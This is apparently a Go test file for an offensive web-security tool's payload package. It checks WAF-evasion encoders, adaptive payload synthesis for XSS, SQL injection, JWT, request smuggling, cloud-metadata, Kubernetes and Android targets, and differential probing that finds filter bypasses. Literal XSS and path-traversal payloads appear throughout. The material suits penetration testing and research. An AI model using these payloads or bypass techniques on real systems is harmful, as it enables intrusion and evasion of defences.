package payload

import (
	"net/http"
	"strings"
	"testing"
)

func TestTransformWebPayloadNewEncoders(t *testing.T) {
	if got := TransformWebPayload(`"><img=1>`, "json_unicode"); !strings.Contains(got, `\u003cimg\u003d1\u003e`) {
		t.Fatalf("unexpected json_unicode output: %q", got)
	}
	if got := TransformWebPayload("ab", "js_unicode"); got != `\u0061\u0062` {
		t.Fatalf("unexpected js_unicode output: %q", got)
	}
	if got := TransformWebPayload("UNION SELECT 1", "sql_versioned"); !strings.Contains(got, "/*!50000UNION*//**/") {
		t.Fatalf("unexpected sql_versioned output: %q", got)
	}
	if got := TransformWebPayload("/etc/passwd", "overlong_utf8"); got != "%c0%afetc%c0%afpasswd" {
		t.Fatalf("unexpected overlong_utf8 output: %q", got)
	}
	bom := TransformWebPayload("<a/>", "utf16be_bom")
	if len(bom) != 2+2*4 || bom[0] != 0xFE || bom[1] != 0xFF {
		t.Fatalf("unexpected utf16be_bom header/len: %x", bom)
	}
}

func TestSynthesizeAdaptivePayloadsAllDomains(t *testing.T) {
	domains := []struct {
		cls string
		ctx string
		sub string
	}{
		{"xss", "css_style", "ontoggle"},
		{"graphql", "graphql", "__schema"},
		{"jwt", "jwt", "eyJhbGciOiJub25l"},
		{"grpc", "grpc", "grpc-metadata"},
		{"smuggling", "raw_http", "Transfer-Encoding"},
		{"cloud_metadata", "cloud", "169.254.169.254"},
		{"k8s_rbac", "k8s", "SelfSubjectAccessReview"},
		{"cicd", "yaml", "pull_request_target"},
		{"firebase_baas", "baas", "shallow=true"},
		{"android_intent", "adb", "am start"},
		{"android_provider", "adb", "content query"},
		{"android_webview", "webview", "file:///"},
		{"android_frida", "frida", "TrustManagerImpl"},
	}
	for _, tc := range domains {
		cands := SynthesizeAdaptivePayloads(AdaptiveSpec{
			VulnClass:   tc.cls,
			Context:     tc.ctx,
			WAFVendor:   "generic",
			TargetHost:  "target.example",
			CallbackURL: "https://oast.example/cb",
		})
		if len(cands) == 0 {
			t.Fatalf("expected candidates for %s/%s", tc.cls, tc.ctx)
		}
		joined := ""
		for _, c := range cands {
			joined += c.Payload + "\n"
		}
		if !strings.Contains(joined, tc.sub) {
			t.Errorf("%s expected substring %q in payloads, got:\n%s", tc.cls, tc.sub, joined)
		}
	}
}

func TestAnalyzeBypassResponsesIsolatesBlockedKeywords(t *testing.T) {
	probes := BuildDifferentialProbeSet("web", "xss", "1", "n1")
	if len(probes) < 8 {
		t.Fatalf("expected >=8 XSS differential probes, got %d", len(probes))
	}

	var results []ProbeResult
	var base ProbeResult
	for _, p := range probes {
		pr := ProbeResult{Probe: p}
		switch p.TokenTested {
		case "<script>", "onerror=":
			pr.StatusCode = http.StatusForbidden
			pr.BlockedByWAF = true
			pr.WAFVendor = "revproxy_gw"
			pr.BodySnippet = "Zugriff verweigert"
		default:
			pr.StatusCode = http.StatusOK
			pr.ReflectedRaw = true
			pr.ReflectedHTML = true
		}
		if p.Layer == "baseline" {
			base = pr
		}
		results = append(results, pr)
	}

	rep := AnalyzeBypassResponses("web", "xss", base, results, "script-src 'self' 'unsafe-inline'")
	if !rep.BypassDiscovered {
		t.Fatalf("expected BypassDiscovered=true when <details ontoggle> passes with 200")
	}
	if rep.DetectedWAF != "revproxy_gw" {
		t.Fatalf("expected DetectedWAF=revproxy_gw, got %q", rep.DetectedWAF)
	}
	if len(rep.BlockedTokens) != 2 {
		t.Fatalf("expected 2 blocked tokens (<script>, onerror=), got %v", rep.BlockedTokens)
	}
	if len(rep.RecommendedPayloads) == 0 {
		t.Fatalf("expected synthesized adaptive payloads in report")
	}
	if len(rep.WinningBypasses) == 0 {
		t.Fatalf("expected WinningBypasses to capture passing differential layers")
	}
}

func TestTransformWebPayloadExtendedDeepEncoders(t *testing.T) {
	if got := TransformWebPayload("<a=1>", "css_hex"); !strings.Contains(got, `\3c a\3d 1\3e `) {
		t.Fatalf("unexpected css_hex: %q", got)
	}
	if got := TransformWebPayload("AB", "js_fromcharcode"); got != "String.fromCharCode(65,66)" {
		t.Fatalf("unexpected js_fromcharcode: %q", got)
	}
	if got := TransformWebPayload("A", "js_octal"); got != `\101` {
		t.Fatalf("unexpected js_octal: %q", got)
	}
	if got := TransformWebPayload("admin", "sql_hex"); got != "0x61646d696e" {
		t.Fatalf("unexpected sql_hex: %q", got)
	}
	if got := TransformWebPayload("AB", "sql_char"); got != "CHAR(65,66)" {
		t.Fatalf("unexpected sql_char: %q", got)
	}
	if got := TransformWebPayload("ab", "url_full_hex"); got != "%61%62" {
		t.Fatalf("unexpected url_full_hex: %q", got)
	}
	if got := TransformWebPayload("a b", "whitespace_tab_nl"); got != "a%09b" {
		t.Fatalf("unexpected whitespace_tab_nl: %q", got)
	}
	if got := TransformWebPayload("/admin/users", "path_semicolon"); got != "/..;/admin/..;/users" {
		t.Fatalf("unexpected path_semicolon: %q", got)
	}
}

func TestSynthesizeAdaptivePayloadsConstraintFilterAndMultiDomainProbes(t *testing.T) {
	cands := SynthesizeAdaptivePayloads(AdaptiveSpec{
		VulnClass:     "xss",
		Context:       "html_text",
		BlockedTokens: []string{"<script>", "onerror="},
	})
	if len(cands) < 4 {
		t.Fatalf("expected >=4 XSS candidates, got %d", len(cands))
	}
	if !cands[0].ConstraintsMet {
		t.Fatalf("expected highest-ranked XSS candidate to satisfy constraints, got %+v", cands[0])
	}
	seenViolationLast := false
	for _, c := range cands {
		low := strings.ToLower(c.Payload)
		hasBlocked := strings.Contains(low, "<script>") || strings.Contains(low, "onerror=")
		if hasBlocked && c.ConstraintsMet {
			t.Errorf("candidate with blocked token marked ConstraintsMet=true: %+v", c)
		}
		if !c.ConstraintsMet {
			seenViolationLast = true
		} else if seenViolationLast {
			t.Errorf("expected ConstraintsMet=true candidates to sort strictly before false ones")
		}
	}

	// Verify traversal/cmdi/graphql/jwt differential probes + adaptive_bypass layer win capture
	for _, cls := range []string{"traversal", "cmdi", "graphql", "jwt"} {
		ps := BuildDifferentialProbeSet("web", cls, "1", "nn")
		if len(ps) < 3 {
			t.Errorf("%s expected >=3 differential probes, got %d", cls, len(ps))
		}
	}

	adapRes := AnalyzeBypassResponses("web", "xss", ProbeResult{}, []ProbeResult{
		{
			Probe:      DifferentialProbe{ID: "wave1_0", Layer: "adaptive_bypass", TokenTested: "html_details_slash_ontoggle", Method: "POST", ParamIn: "json", ContentType: "application/json", Payload: `"><details/open/ontoggle=confirm(1)>`},
			StatusCode: 200,
			ReflectedRaw: true,
		},
		{
			Probe:      DifferentialProbe{ID: "post_form_alt", Layer: "transport", TokenTested: "POST_form", Method: "POST", ParamIn: "form", ContentType: "application/x-www-form-urlencoded", Payload: "x"},
			StatusCode: 200,
		},
	}, "")
	if !adapRes.BypassDiscovered || len(adapRes.WinningBypasses) != 2 {
		t.Fatalf("expected adaptive_bypass + transport to populate WinningBypasses(2), got discovered=%v wins=%+v", adapRes.BypassDiscovered, adapRes.WinningBypasses)
	}
}

func TestZeroHardcodingAtomicProbesConstraintsAndCryptoSigning(t *testing.T) {
	// 1. Atomic profiler discovers char + transport boundaries without static exploit tables.
	atomicProbes := BuildAtomicConstraintProbes("1", "axtest")
	if len(atomicProbes) < 8 {
		t.Fatalf("expected >=8 atomic probes, got %d", len(atomicProbes))
	}
	hasHTTPFraming := false
	for _, p := range atomicProbes {
		if p.ParamIn == "multipart" || p.ParamIn == "hpp" || p.Framing != "" {
			hasHTTPFraming = true
			break
		}
	}
	if !hasHTTPFraming {
		t.Fatalf("expected atomic probes to cover HTTP transport framings (multipart/hpp/framing)")
	}

	// 2. Dynamic transform track selection responds to blocked tokens without hardcoded lists.
	tracks := SelectAdaptiveTransformTracks([]string{"<", "'", " "}, `()"`, "sqli")
	if len(tracks) == 0 {
		t.Fatalf("expected non-empty transform tracks")
	}

	// 3. SurvivingChars constraint enforcement & procedural MutateForConstraints.
	muts := MutateForConstraints([]string{"<script>alert(1)</script>"}, AdaptiveSpec{
		VulnClass:      "xss",
		BlockedTokens:  []string{"<script>"},
		SurvivingChars: `<>"=()`,
	})
	if len(muts) == 0 {
		t.Fatalf("expected constraint mutations from MutateForConstraints")
	}
	strict := SynthesizeAdaptivePayloads(AdaptiveSpec{
		VulnClass:      "xss",
		SurvivingChars: "abc",
	})
	for _, c := range strict {
		if strings.ContainsAny(c.Payload, "<>\"'();`") && c.ConstraintsMet {
			t.Fatalf("candidate violating SurvivingChars=\"abc\" marked ConstraintsMet=true: %+v", c)
		}
	}

	// 4. Deterministic crypto/HMAC signing transforms for APIs & mobile requests.
	shaOut := TransformWebPayload("artex", "sha256_hex")
	if len(shaOut) != 64 {
		t.Fatalf("unexpected sha256_hex length %d: %q", len(shaOut), shaOut)
	}
	hmacOut := TransformWebPayload("payload", "hmac_sha256:secret")
	if len(hmacOut) != 64 || hmacOut == shaOut {
		t.Fatalf("unexpected hmac_sha256 output: %q", hmacOut)
	}
	if got := TransformWebPayload("a&b", "xml_entity_hex"); !strings.Contains(got, "&#x") {
		t.Fatalf("unexpected xml_entity_hex output: %q", got)
	}
	if len(SupportedWebEncoders()) < 10 || len(SupportedWrapModes()) < 4 {
		t.Fatalf("expected populated SupportedWebEncoders & SupportedWrapModes")
	}
}
